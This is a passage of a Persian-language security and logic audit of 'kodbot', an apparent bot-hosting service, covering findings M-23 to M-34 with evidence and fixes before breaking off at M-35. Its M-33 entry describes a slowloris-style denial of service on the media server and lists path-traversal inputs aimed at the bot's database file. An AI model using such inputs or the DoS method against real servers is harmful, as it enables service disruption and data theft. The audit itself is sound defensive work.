- **راهکار اصلاح:** upsert_user (db/users) مشخص کند که کاربر تازه ساخته شده است (مثلاً مقدار بازگشتی یا بررسی وجود قبل از درج در router) و process_invite فقط برای کاربر جدید و inviter موجود، فعال و غیرمسدود اجرا شود. چون router پیش از handle_start upsert می‌کند، تشخیص جدید بودن باید در router انجام و به handle_start داده شود یا upsert تکراری در handle_start حذف شود.
- **شواهد:** router.py L91: upsert_user(user_id, username, full_name) قبل از L100-L104 handle_start(message, payload). start.py L21: upsert_user(...) دوباره؛ L23-L26: if payload and payload.isdigit(): inviter_id = int(payload); if inviter_id != user_id: process_invite(user_id, inviter_id). invites.py L24-L35: if u and u["invited_by"]: return; UPDATE users SET invited_by=?; UPDATE users SET invite_count = invite_count + 1 WHERE user_id=? (inviter)؛ L44: add_points(inviter_id, 5, ...).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-23 — قابلیت «افزودن متن» همیشه شکست می‌خورد و کاربر در state گیر می‌کند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-08
- **فایل و محل دقیق:**
  - `kodbot/handlers/web/editor.py` — handle_web_add_text (L64-L72)؛ handlers/routes/web.py route_state web_add_text (L269-L273)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/routes/web.py`
- **توضیح مشکل:** handle_web_add_text با set_state(user_id, 'web_add_text') بدون data فراخوانی می‌شود و project_id موجود در state قبلی (web_editing) را پاک می‌کند. route_state سپس project_id=None می‌بیند، پیام «ابتدا یک پروژه را باز کنید» می‌دهد و بدون clear_state برمی‌گردد؛ پس هر پیام بعدی کاربر همان خطا را می‌گیرد تا /menu یا callback دیگری بزند. علاوه بر این، چون project_id از state حذف شده، دکمه‌های بعدی ویرایش (web_edit_html_code، web_add_* و...) هم پروژه را گم می‌کنند.
- **شرایط وقوع:** کاربر در ویرایش پروژه روی «📝 متن» یا «➕ المان» (callback web_add_text) می‌زند و متن می‌فرستد.
- **تأثیر احتمالی:** قابلیت فعال «افزودن متن» کاملاً از کار افتاده و تجربه‌ی گیر کردن در FSM.
- **دلیل قرار گرفتن در سطح متوسط:** مسیر قابلیت شکسته با اثر محدود؛ متوسط.
- **راهکار اصلاح:** در handle_web_add_text، project_id را از get_state خوانده و با مالکیت (SELECT ... WHERE id=? AND user_id=?) بررسی کرده و در data state جدید بگذارید (مثل handle_web_edit_html_code)؛ اگر نبود پیام خطا بدهید و state را تنظیم نکنید. در route_state شاخه‌ی بدون project_id، clear_state صدا زده شود (مثل شاخه‌های web_raw_*).
- **شواهد:** harness: cb('web_edit_project:1') → state {'state':'web_editing','data':{'project_id':1}}؛ cb('web_add_text') → {'state':'web_add_text','data':{}}؛ msg('hello text') → «❌ ابتدا یک پروژه را باز کنید.» و state همچنان web_add_text؛ پیام دوم همان پاسخ؛ html پروژه تغییری نکرد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-24 — آیتم خریداری‌شده‌ی «حافظه اضافی» (extra_memory_mb) هرگز در سقف حافظه‌ی ربات اعمال نمی‌شود

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-07, G6-12
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — start_bot_process (L127-L136)
  - `kodbot/handlers/commerce/shop.py` — handle_buy_item (L64-L84)
- **فایلهای مرتبط دیگر:** `kodbot/access/plans.py`, `kodbot/handlers/commerce/shop.py`
- **توضیح مشکل:** سقف RLIMIT_AS فقط از plan['max_memory_mb'] ساخته می‌شود و ستون users.extra_memory_mb که در فروشگاه با امتیاز خریده می‌شود (shop.py: extra_memory → extra_memory_mb +100) در هیچ جای کد اجرایی خوانده نمی‌شود (فقط در پروفایل نمایش داده می‌شود).
  - _جنبهی تکمیلی (G6-12):_ خرید آیتم امتیاز را کم و ستون‌های extra_memory_mb/extra_log_days/extra_bandwidth_gb را زیاد می‌کند، اما هیچ کدی این ستون‌ها را مصرف نمی‌کند: services/hosting/process.py L127-L128 سقف حافظه را فقط از plan['max_memory_mb'] می‌گیرد، access/plans.check_plan_limit فقط extra_bots/extra_libraries را لحاظ می‌کند، و نگهداری لاگ/پهنای باند هیچ‌جا اعمال نمی‌شود. کاربر برای چیزی پرداخت می‌کند که تحویل نمی‌شود.
- **شرایط وقوع:** کاربری که «💾 حافظه اضافی» خریده و ربات اجرا می‌کند.
- **تأثیر احتمالی:** کاربر بابت قابلیتی پرداخت می‌کند که تحویل نمی‌شود؛ ربات‌های پرمصرف همچنان با سقف پلن پایه شکست می‌خورند.
- **دلیل قرار گرفتن در سطح متوسط:** ناسازگاری بین ماژول‌ها با اثر مالی محدود = متوسط.
- **راهکار اصلاح:** max_mem_mb = plan max_memory_mb + u.get('extra_memory_mb', 0) (با یک بار get_user)؛ ترجیحاً یک تابع get_effective_limits در access/plans برای هم‌خوانی با extra_bots/extra_libraries.
- **شواهد:** هارنس: users.extra_memory_mb=500 برای کاربر free، سپس start_bot_process و اجرای preexec_fn ضبط‌شده → RLIMIT_AS = 78643200 بایت (75MB = 50×1.5)، بدون اثر ۵۰۰MB. ripgrep: extra_memory_mb فقط در schema، shop.py، profile.py و admin/users.py.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-25 — نصب خودکار پس از تأیید استقرار ردیف تکراری library_installs می‌سازد و سهمیه‌ی کتابخانه‌ی کاربر را به‌اشتباه پر می‌کند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G2-02
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/requirements.py` — auto_install_bot_requirements / do_auto_install (L177-L231)
- **فایلهای مرتبط دیگر:** `kodbot/access/plans.py`
- **توضیح مشکل:** برخلاف install_bot_requirements_sync (L110-L119 و L131) که اول چک می‌کند کتابخانه قبلاً برای همین کاربر ثبت شده یا نه، نسخه‌ی پس‌زمینه برای هر کتابخانه بدون شرط check_plan_limit می‌زند و بعد از هر نصب موفق یک ردیف جدید INSERT می‌کند. check_plan_limit('libraries') تعداد ردیف‌ها (نه نام‌های یکتا) را می‌شمارد؛ پس هر تأیید استقرار/ربات دوم با همان importها سهمیه را مصرف می‌کند و کتابخانه‌ی قبلاً نصب‌شده هم به‌خاطر سقف پرشده 'skipped_over_limit' می‌شود. همچنین فهرست requirements یکتا نمی‌شود، سقف زمان کلی ندارد (برخلاف deadline نسخه‌ی همگام) و نام کتابخانه‌ها بدون _md_code داخل پیام Markdown گذاشته می‌شود (پیام با نام دارای بک‌تیک/ستاره ارسال نمی‌شود).
- **شرایط وقوع:** کاربری که پلنش اجازه‌ی چند کتابخانه می‌دهد دو بار ربات با import مشترک مستقر کند، یا requirements.txt نام تکراری داشته باشد.
- **تأثیر احتمالی:** کاربر پولی به سقف کاذب کتابخانه می‌رسد و نصب‌های بعدی (دستی و خودکار) رد می‌شوند؛ ناسازگاری شمارش بین دو مسیر نصب؛ پیام نتیجه ممکن است اصلاً نرسد.
- **دلیل قرار گرفتن در سطح متوسط:** باگ منطقی محدود که سهمیه‌ی پلن پرداختی را خراب می‌کند ولی امنیتی/از دست رفتن داده نیست → متوسط.
- **راهکار اصلاح:** do_auto_install حذف و به جای آن install_bot_requirements_sync (که 'already' و deadline دارد) فراخوانی شود؛ پیام نتیجه از روی dict خروجی و با _md_code ساخته شود. collect_bot_requirements خروجی را (case-insensitive) یکتا کند. در صورت نیاز یک UNIQUE ایندکس جزئی یا شمارش DISTINCT LOWER(library_name) در check_plan_limit (فایل access/plans.py) هماهنگ شود.
- **شواهد:** اجرای پویا: کاربر free با extra_libraries=2، سه بار auto_install_bot_requirements برای ربات با `import requests` → جدول library_installs: [(5,'requests','installed')×3] و check_plan_limit(5,'libraries') → (False, 'به حداکثر تعداد کتابخانه (3) رسیده‌اید'). کد L191-L195 بدون بررسی وجود قبلی و L205-L211 INSERT بی‌قید؛ L223 f'`{l}`' بدون _md_code.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-26 — اسکن import نام ماژول را مستقیم به‌عنوان نام پکیج pip نصب می‌کند (نصب پکیج اشتباه/squatting)

- **دسته:** منطقی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G2-04
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/requirements.py` — collect_bot_requirements (L78-L85)، extract_imports_from_file (L148-L166)
- **فایلهای مرتبط دیگر:** `kodbot/config/constants.py`
- **توضیح مشکل:** وقتی requirements.txt نیست، نام ماژول سطح‌بالای هر import (مثلاً telegram، dotenv، cv2، PIL، yaml، sklearn، jwt، bs4، Crypto) عیناً به pip داده می‌شود، در حالی که نام توزیع در PyPI متفاوت است (python-telegram-bot، python-dotenv، opencv-python، Pillow، PyYAML، scikit-learn، PyJWT، beautifulsoup4، pycryptodome). نتیجه یا شکست نصب است یا نصب یک پکیج نامرتبط/قدیمی هم‌نام در site-packages مشترک که ماژول پکیج درستِ ربات‌های دیگر را بازنویسی می‌کند.
- **شرایط وقوع:** استقرار/redeploy رباتی بدون requirements.txt که یکی از این ماژول‌های رایج (به‌ویژه telegram یا dotenv در ربات‌های بله) را import کند.
- **تأثیر احتمالی:** ربات کاربر اجرا نمی‌شود یا با پکیج اشتباه اجرا می‌شود؛ پکیج هم‌نام اشتباه ممکن است ماژول پکیج درست ربات‌های دیگر کاربران را خراب کند؛ سهمیه‌ی کتابخانه برای پکیج بی‌فایده مصرف می‌شود.
- **دلیل قرار گرفتن در سطح متوسط:** خطای منطقی در یک قابلیت اصلی (نصب خودکار) با اثر روی سایر ربات‌ها ولی بدون نقض امنیتی مستقیم → متوسط.
- **راهکار اصلاح:** یک جدول نگاشت ثابت import→distribution برای ماژول‌های رایج در config/constants.py اضافه و در collect_bot_requirements اعمال شود؛ ماژول‌هایی که نگاشت مطمئن ندارند و در approved_libraries نیستند به‌جای نصب کورکورانه در خروجی به‌عنوان «نیاز به requirements.txt/تأیید» گزارش شوند (رفتار نصب نام‌های معمولی که نام توزیع = نام ماژول است حفظ شود).
- **شواهد:** اجرای پویا: main.py با `import requests\nimport foo.bar\nfrom . import x\nimport mylocal` → collect_bot_requirements خروجی ['foo','requests'] (نام ماژول خام). کد L82-L85 بدون هیچ نگاشتی mod را به libs اضافه می‌کند و L121 همان را pip install می‌کند.
- **وضعیت اصلاح:** 🟡 رفع جزئی (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-27 — قرعه‌کشی انجام‌شده دوباره قابل اجراست و جوایز تکرار می‌شوند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-11
- **فایل و محل دقیق:**
  - `kodbot/services/lottery.py` — draw_lottery (L14-L58)
- **توضیح مشکل:** وضعیت lottery (active/drawn) بررسی نمی‌شود؛ do_draw:<id> برای قرعه‌کشی drawn دوباره برنده انتخاب، ۵۰ امتیاز دیگر اعطا و پیام برنده ارسال می‌کند. انتخاب و به‌روزرسانی وضعیت اتمیک نیست (دو کلیک همزمان). اگر lottery وجود نداشته باشد ولی ورودی داشته باشد lottery['max_winners'] روی None خطا می‌دهد.
- **شرایط وقوع:** دو بار کلیک مدیر روی دکمه‌ی قرعه‌کشی یا ارسال مجدد callback do_draw:<id>.
- **تأثیر احتمالی:** امتیاز تکراری و اعلام برندگان متفاوت/متناقض برای یک قرعه‌کشی.
- **دلیل قرار گرفتن در سطح متوسط:** فقط مدیر می‌تواند فعال کند ولی خطای انسانی رایج (دابل‌کلیک) به ناسازگاری داده‌ی امتیاز منجر می‌شود.
- **راهکار اصلاح:** ابتدا اتمیک claim: 'UPDATE lotteries SET status='drawn', drawn_at=? WHERE id=? AND status='active'' و فقط با rowcount==1 ادامه بده؛ در غیر این صورت پیام «قبلاً انجام شده». ثبت برندگان (مثلاً ستون/جدول) برای ممیزی.
- **شواهد:** Harness: lottery با یک شرکت‌کننده؛ draw_lottery دو بار → points کاربر 222 = 100 (دو بار ۵۰).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-28 — فعال‌سازی اشتراک idempotent نیست: successful_payment تکراری یا دو کلیک همزمان در مسیر رایگان، اشتراک/امتیاز/رکورد پرداخت را دوبار ثبت می‌کند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G8-08
- **فایل و محل دقیق:**
  - `kodbot/services/payments.py` — _activate_subscription (L35-L94)
- **فایلهای مرتبط دیگر:** `kodbot/db/schema.py`, `kodbot/handlers/commerce/subscription.py`
- **توضیح مشکل:** هیچ بررسی‌ای برای وجود پرداخت قبلی با همان transaction_id/payload انجام نمی‌شود و ستون transaction_id محدودیت UNIQUE ندارد. در مسیر رایگان (handle_pay_now) state پس از خواندن پاک می‌شود و دو callback همزمان (۱۶ ترد) هر دو از چک عبور می‌کنند.
- **شرایط وقوع:** تحویل دوباره‌ی آپدیت successful_payment یا پردازش همزمان دو pay_now با تخفیف ۱۰۰٪.
- **تأثیر احتمالی:** دو برابر شدن امتیاز هدیه و امتیاز خرید، total_spent و basic_buy_count غلط، رکورد payments تکراری (گزارش درآمد غلط).
- **دلیل قرار گرفتن در سطح متوسط:** ناسازگاری مالی محدود با شرایط وقوع غیرمعمول.
- **راهکار اصلاح:** UNIQUE INDEX روی payments(transaction_id) برای مقادیر غیرخالی و روی payload در schema (مهاجرت IF NOT EXISTS)؛ در _activate_subscription ابتدا INSERT پرداخت با 'INSERT OR IGNORE' و اگر rowcount==0 بود بقیه‌ی کار را انجام نده؛ همه در یک تراکنش. در مسیر رایگان payload یکتا (مثلاً شناسه‌ی state) استفاده شود.
- **شواهد:** Harness: دو بار process_update با همان successful_payment (charge 'TX1') → دو ردیف payments با TX1، points=340 (دو برابر)، total_spent=100000، basic_buy_count=2.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-29 — محدودیت scraper برای پلن‌های بدون تاریخ انقضا (اعطای دستی ادمین و Enterprise) به پلن رایگان سقوط می‌کند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-04, G5-06
- **فایل و محل دقیق:**
  - `kodbot/services/web_scrape.py` — _get_scrape_limit (L39-L52)
  - `kodbot/handlers/admin/users.py` — handle_set_user_plan (L261-L284)؛ همچنین requests.handle_admin_approve_enterprise (L110-L116)؛ مصرف‌کننده: services/web_scrape._get_scrape_limit (L39-L52)
- **فایلهای مرتبط دیگر:** `kodbot/access/plans.py`, `kodbot/handlers/admin/requests.py`, `kodbot/handlers/admin/users.py`, `kodbot/services/payments.py`
- **توضیح مشکل:** پلن فقط وقتی معتبر شمرده می‌شود که plan_expires_at مقدار داشته و از اکنون بزرگ‌تر باشد. اما مسیرهای دیگر پلن را بدون expiry تنظیم می‌کنند: admin/users.py L275 (`UPDATE users SET plan=? WHERE user_id=?`) و admin/requests.py L113 (تأیید Enterprise: `SET plan='enterprise'`). در این حالت کاربر Enterprise/حرفه‌ای در ابزار استخراج فقط سهمیه‌ی رایگان (1 در روز، 100KB) می‌گیرد؛ در حالی که بقیه‌ی برنامه (مثلاً دستیار وب و هاستینگ) همان پلن را بدون بررسی انقضا قبول می‌کند — ناسازگاری بین ماژول‌ها.
  - _جنبهی تکمیلی (G5-06):_ مسیر پرداخت (services/payments._activate_subscription) همیشه plan و plan_expires_at را با هم تنظیم می‌کند. اما handle_set_user_plan و تأیید سازمانی فقط ستون plan را عوض می‌کنند. _get_scrape_limit فقط وقتی پلن را معتبر می‌داند که plan_expires_at از الان بزرگ‌تر باشد؛ برای NULL یا تاریخ گذشته، پلن را 'free' می‌گیرد. پروفایل هم «انقضای پلن: ندارد» یا تاریخ قدیمی را نشان می‌دهد. handle_set_user_plan وجود کاربر را هم بررسی نمی‌کند (UPDATE روی ۰ ردیف و باز هم پیام موفقیت).
- **شرایط وقوع:** ادمین پلن کاربری را دستی تغییر می‌دهد یا درخواست Enterprise را تأیید می‌کند؛ سپس کاربر از ابزار استخراج استفاده می‌کند.
- **تأثیر احتمالی:** کاربران پولی/سازمانی از قابلیت پلن خود محروم می‌شوند؛ رفتار متناقض با سایر بخش‌ها.
- **دلیل قرار گرفتن در سطح متوسط:** باگ منطقی محدود به یک قابلیت با اثر مستقیم بر مشتریان پولی؛ متوسط.
- **راهکار اصلاح:** یک تابع واحد «پلن مؤثر» (مثلاً access/plans.get_effective_plan) که قاعده‌ی انقضا را یکسان اعمال کند: NULL یعنی بدون انقضا (پلن دستی/سازمانی)، تاریخ گذشته یعنی free؛ _get_scrape_limit و سایر بخش‌ها از همان استفاده کنند. این با یافته‌ی شناخته‌شده‌ی «plan_expires_at جز در web_scrape اعمال نمی‌شود» هماهنگ اصلاح شود.
- **شواهد:** harness: `UPDATE users SET plan='enterprise', plan_expires_at=NULL` سپس `_get_scrape_limit(U)` → {'daily': 1, 'max_kb': 100, 'plan': 'free'}. کد: `if expires and expires > datetime.now().isoformat(): plan = row["plan"] or "free"`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-30 — شمارنده‌ی ری‌استارت watchdog هرگز کاهش/ریست نمی‌شود؛ ربات سالم با کرش‌های پراکنده برای همیشه error می‌شود

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-04
- **فایل و محل دقیق:**
  - `kodbot/tasks/watchdog.py` — watchdog_monitor (L61-L90)؛ process.start_bot_process (L82-L92)
- **فایلهای مرتبط دیگر:** `kodbot/services/hosting/process.py`
- **توضیح مشکل:** watchdog پیش از فراخوانی start_bot_process فقط شرط restart_count < MAX_RESTART_ATTEMPTS را می‌سنجد و به RESTART_COOLDOWN و bot_last_restart توجه نمی‌کند؛ منطق ریست‌پس‌از‌cooldown در start_bot_process (L86-L92) از مسیر watchdog هرگز اجرا نمی‌شود. موفقیت طولانی‌مدت ربات هم شمارنده را صفر نمی‌کند. پس رباتی که مثلاً روزی یک بار کرش می‌کند، پس از ۵ کرش در طول عمر سرور برای همیشه status='error' می‌گیرد.
- **شرایط وقوع:** ربات running که در فواصل طولانی (بیشتر از cooldown) گاه‌به‌گاه کرش می‌کند؛ بدون ری‌استارت سرور.
- **تأثیر احتمالی:** توقف دائمی ربات‌های کاربران (هسته‌ی سرویس میزبانی) و نیاز به دخالت دستی.
- **دلیل قرار گرفتن در سطح متوسط:** خطای منطقی محدود ولی در مسیر اصلی قابلیت auto-restart = متوسط.
- **راهکار اصلاح:** در watchdog قبل از تصمیم، اگر now - bot_last_restart >= RESTART_COOLDOWN شمارنده صفر شود (یک تابع مشترک در process برای تصمیم «مجاز به ری‌استارت؟» تا منطق تکرار نشود)، یا شمارنده وقتی پروسه بیشتر از cooldown زنده مانده ریست شود.
- **شواهد:** هارنس: ساعت جعلی هر سیکل watchdog یک روز جلو می‌رود و پروسه‌ی جعلی crash می‌شود → ۵ پیام «🔄 ... تلاش #1..#5» و سپس «❌ ... به‌طور مکرر کرش می‌کند»؛ وضعیت نهایی {'status': 'error'} و bot_restart_count={1: 5} با وجود فاصله‌ی ۸۶۴۰۰ ثانیه (بیشتر از RESTART_COOLDOWN=300). کد L63: 'if restart_count < MAX_RESTART_ATTEMPTS:' بدون بررسی زمان.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-31 — تبدیل تاریخ خورشیدی و نام روز هفته هر دو نادرست‌اند

- **دسته:** منطقی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-16, G5-17, G8-22
- **فایل و محل دقیق:**
  - `kodbot/utils/jalali.py` — gregorian_to_jalali (L15-L67)، format_persian_datetime (L70-L78)
  - `kodbot/utils/jalali.py` — format_persian_date/format_persian_datetime — استفاده در stats.handle_realtime_stats (L48) و handle_stats_dashboard (L78, L109)
  - `tests/test_services.py` — JalaliTests (L100-L115) + services/reports.handle_weekly_stats_send (L49-L56)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/stats.py`, `kodbot/services/reports.py`, `tests/test_services.py`
- **توضیح مشکل:** الگوریتم سال را حدود ۶۲۱ سال جلوتر و روز/ماه را جابه‌جا محاسبه می‌کند (jd و jm در L54-L61 برعکس) و ماه‌های >12 تولید می‌کند. PERSIAN_WEEKDAYS از شنبه شروع می‌شود ولی با dt.weekday() (دوشنبه=0) اندیس‌گذاری می‌شود. bare except هم همه‌چیز را می‌بلعد.
  - _جنبهی تکمیلی (G5-17):_ باگ شناخته‌شده‌ی REFACTORING_REPORT §12 دوباره تأیید شد. آمار لحظه‌ای و برچسب‌های داشبورد این بخش (و گزارش هفتگی: «2 نامعلوم 2027») تاریخ شمسی نادرست نشان می‌دهند.
  - _جنبهی تکمیلی (G8-22):_ format_persian_date (utils/jalali) سال/ماه غلط می‌دهد و در گزارش هفتگی مدیر 'دوره: 2 نامعلوم 2027 تا 3 اسفند 2027' چاپ می‌شود. test_current_behaviour_is_preserved خروجی غلط (2027,2,1) را assert می‌کند، پس اصلاح ریشه‌ای جلالی این تست را می‌شکند.
- **شرایط وقوع:** هر نمایش تاریخ فارسی: آمار مدیر، گزارش هفتگی، لاگ HTML ربات‌ها.
- **تأثیر احتمالی:** تاریخ‌ها و روزهای نمایش‌داده‌شده به کاربران و مدیران غلط است (مثلاً پنجشنبه 2026-11-26 → «سه‌شنبه 3 اسفند 2027»).
- **دلیل قرار گرفتن در سطح متوسط:** باگ منطقی محدود به نمایش، بدون اثر روی داده.
- **راهکار اصلاح:** جایگزینی با الگوریتم استاندارد jalaali (بدون وابستگی جدید) و اندیس روز (dt.weekday()+2)%7؛ except محدود به (ValueError, AttributeError). تست‌های test_services باید به‌روز شوند: test_current_behaviour_is_preserved که (2027,2,1) را assert می‌کند حذف/اصلاح و expectedFailure از test_correct_jalali_conversion_known_bug برداشته شود. تغییر رفتار خروجی کاربر مستند شود.
- **شواهد:** Harness: gregorian_to_jalali(2026,3,21)=(2027,2,1) [درست (1405,1,1)]؛ (2000,1,1)=(2000,15,4) [درست (1378,10,11)]؛ (2026,11,26)=(2027,12,3) [درست (1405,9,5)]؛ format_persian_datetime(شنبه 2026-03-21)='پنج‌شنبه 1 اردیبهشت 2027 - 10:00:00'. مقادیر درست با الگوریتم مرجع jalaali محاسبه شد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-32 — staging جریان قبلی هنگام شروع جریان دیگر رها می‌شود؛ مصرف دیسک بدون سقف تا ۲۴ ساعت

- **دسته:** پایداری | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-12
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/deploy.py` — handle_deploy_new (L56)؛ همچنین env.py handle_bot_env_add (L75)، handle_bot_env_import (L89)، database.py handle_bot_db_up (L176)، _db_pick_or_continue/_db_dispatch_op (set_state بدون abort)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/hosting/database.py`, `kodbot/handlers/hosting/env.py`, `kodbot/services/hosting/staging.py`
- **توضیح مشکل:** _abort_managed_flow (پاک کردن staging) فقط در /start، /menu، flow_cancel، handle_bot_db، handle_bot_env و handle_bot_update صدا زده می‌شود. handle_deploy_new و چند handler دیگر state را مستقیم بازنویسی می‌کنند؛ اگر کاربر وسط استقرار/آپدیت/جایگزینی DB باشد (staging با zip تا ۵۰MB و پروژه‌ی بازشده تا ۱۰۰MB یا بسته‌ی DB)، staging_id از دست می‌رود و پوشه تا cleanup_old_staging (STAGING_MAX_AGE_HOURS=24) می‌ماند. چرخه‌ی «آپلود zip ← deploy_new» سقفی ندارد و هیچ درخواستی هم برای مدیر ثبت نمی‌کند، پس می‌تواند ظرف چند ساعت Volume را پر کند.
- **شرایط وقوع:** شروع جریان جدید از دکمه‌های inline (مثلاً «🚀 استقرار» یا «➕ افزودن متغیر») در میانه‌ی یک جریان مدیریت‌شده؛ یا تکرار عمدی.
- **تأثیر احتمالی:** نشت دیسک تا ۲۴ ساعت؛ در سوءاستفاده، پرشدن دیسک و اختلال کل سرویس.
- **دلیل قرار گرفتن در سطح متوسط:** مسیر دیگری برای فرسایش دیسک، موقتی و نیازمند تکرار؛ متوسط.
- **راهکار اصلاح:** helper واحد start_managed_flow(uid, state, data) در common.py که ابتدا _abort_managed_flow(uid) و سپس set_state کند و در همه‌ی handlerهای شروع جریان (deploy_new، bot_env_add، bot_env_import، bot_db_up و set_stateهای bot_db_*) استفاده شود؛ به‌علاوه سقف تعداد/حجم staging هم‌زمان هر کاربر در services/hosting/staging.new_staging_dir.
- **شواهد:** deploy.py L56 set_state(user_id, 'deploy_waiting_name') بدون abort؛ env.py L75 و L89؛ database.py L176؛ common.py L40-L49 تنها مسیر پاک‌سازی؛ services/hosting/staging.py L32-L53 فقط موارد قدیمی‌تر از max_age_hours را حذف می‌کند.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-33 — Media Server عمومی بدون timeout سوکت، بدون سقف thread و با خواندن کل فایل در حافظه (DoS روی کل پروسه)

- **دسته:** پایداری | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G7-15
- **فایل و محل دقیق:**
  - `kodbot/media/server.py` — _MediaRequestHandler.do_GET (L128-L155)، _run_media_server (L193-L198)
- **توضیح مشکل:** ThreadingHTTPServer برای هر اتصال یک thread می‌سازد و BaseHTTPRequestHandler.timeout=None است؛ اتصال‌های باز و بی‌کار (slowloris) thread را برای همیشه نگه می‌دارند. do_GET کل فایل را با read_bytes در حافظه می‌خواند. این سرور در همان پروسه‌ی کدبات روی PORT عمومی Railway اجرا می‌شود و بدون احراز هویت است.
- **شرایط وقوع:** هرکسی که دامنه‌ی عمومی سرویس را بداند هزاران اتصال باز نگه دارد، یا درخواست‌های هم‌زمان برای یک فایل بزرگ بفرستد.
- **تأثیر احتمالی:** اتمام thread/حافظه در پروسه‌ی اصلی → عدم امکان ساخت thread برای workerها/_run_async/watchdog یا OOM و از کار افتادن کل ربات.
- **دلیل قرار گرفتن در سطح متوسط:** DoS از راه دور ولی نیازمند دانستن دامنه‌ی عمومی؛ /media فقط نام تصادفی ۲۴ کاراکتری را سرو می‌کند و path traversal بسته است → متوسط (قابل ارتقا توسط هماهنگ‌کننده).
- **راهکار اصلاح:** timeout کلاس handler (مثلاً 15 ثانیه)، محدود کردن هم‌زمانی با BoundedSemaphore در process_request (یا یک ThreadingHTTPServer با سقف)، و ارسال فایل با shutil.copyfileobj به‌صورت تکه‌ای همراه Content-Length از stat. رفتار /health و قرارداد URL تغییر نمی‌کند.
- **شواهد:** Harness: _MediaRequestHandler.timeout = None. _resolve_media_path با ورودی‌های ..%2f، %2e%2e، symlink به kodbot.db، sub%2fa.txt، '.'، دو بار encode → همه None (traversal بسته)؛ '/media/a%00b' → ValueError (در do_GET به 500 و log.error تبدیل می‌شود). کد L146: `data = file_path.read_bytes()`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-34 — نشت file descriptor فایل لاگ در هر اجرای ربات

- **دسته:** پایداری | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G1-05
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/process.py` — start_bot_process (L111-L112, L152-L160, L185-L194)
- **توضیح مشکل:** lf = open(log_file, 'w') در پروسه‌ی والد باز می‌شود و پس از Popen (که fd را برای فرزند dup می‌کند) هرگز بسته نمی‌شود؛ در مسیر استثنا هم بسته نمی‌شود. هر start/restart/auto-restart یک fd دائمی در پروسه‌ی کدبات باقی می‌گذارد. بعد از حذف ربات هم inode لاگ حذف‌شده با این fd باز زنده می‌ماند و فضای دیسک آزاد نمی‌شود.
- **شرایط وقوع:** هر اجرای start_bot_process (تأیید، ری‌استارت، استقرار دوباره، آپدیت، عملیات دیتابیس، watchdog).
- **تأثیر احتمالی:** با گذشت زمان رسیدن به سقف nofile و خطای Too many open files در کل کدبات (سوکت‌ها، SQLite، فایل‌ها)؛ نگه‌داشتن فضای دیسک فایل‌های حذف‌شده.
- **دلیل قرار گرفتن در سطح متوسط:** مدیریت ناقص منابع که در اجرای طولانی به اختلال می‌رسد = متوسط.
- **راهکار اصلاح:** باز کردن لاگ با with یا بستن lf بلافاصله پس از Popen (و در except)؛ فرزند نسخه‌ی خودش را دارد.
- **شواهد:** هارنس: open ماژول process با نسخه‌ی ردیاب جایگزین شد و start_bot_process سه بار اجرا شد → 'files opened by start_bot_process: 3 still open: 3'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-35 — درخواست آپدیت در وضعیت 'processing' پس از کرش هرگز پاک/لغو نمی‌شود

- **دسته:** پایداری | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G2-13, G3-05
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/updates.py` — cancel_pending_updates_for_bot (L204-L224، شرط L209)؛ مرتبط: handlers/hosting/update.py _pending_update_for_bot (L52-L63) و handle_admin_approve_update (L283-L293)
  - `kodbot/handlers/hosting/update.py` — handle_admin_approve_update (L276-L293)، _do_apply_update_request (L296-L370)، _pending_update_for_bot (L52-L63)
- **فایلهای مرتبط دیگر:** `kodbot/app.py`, `kodbot/handlers/hosting/update.py`
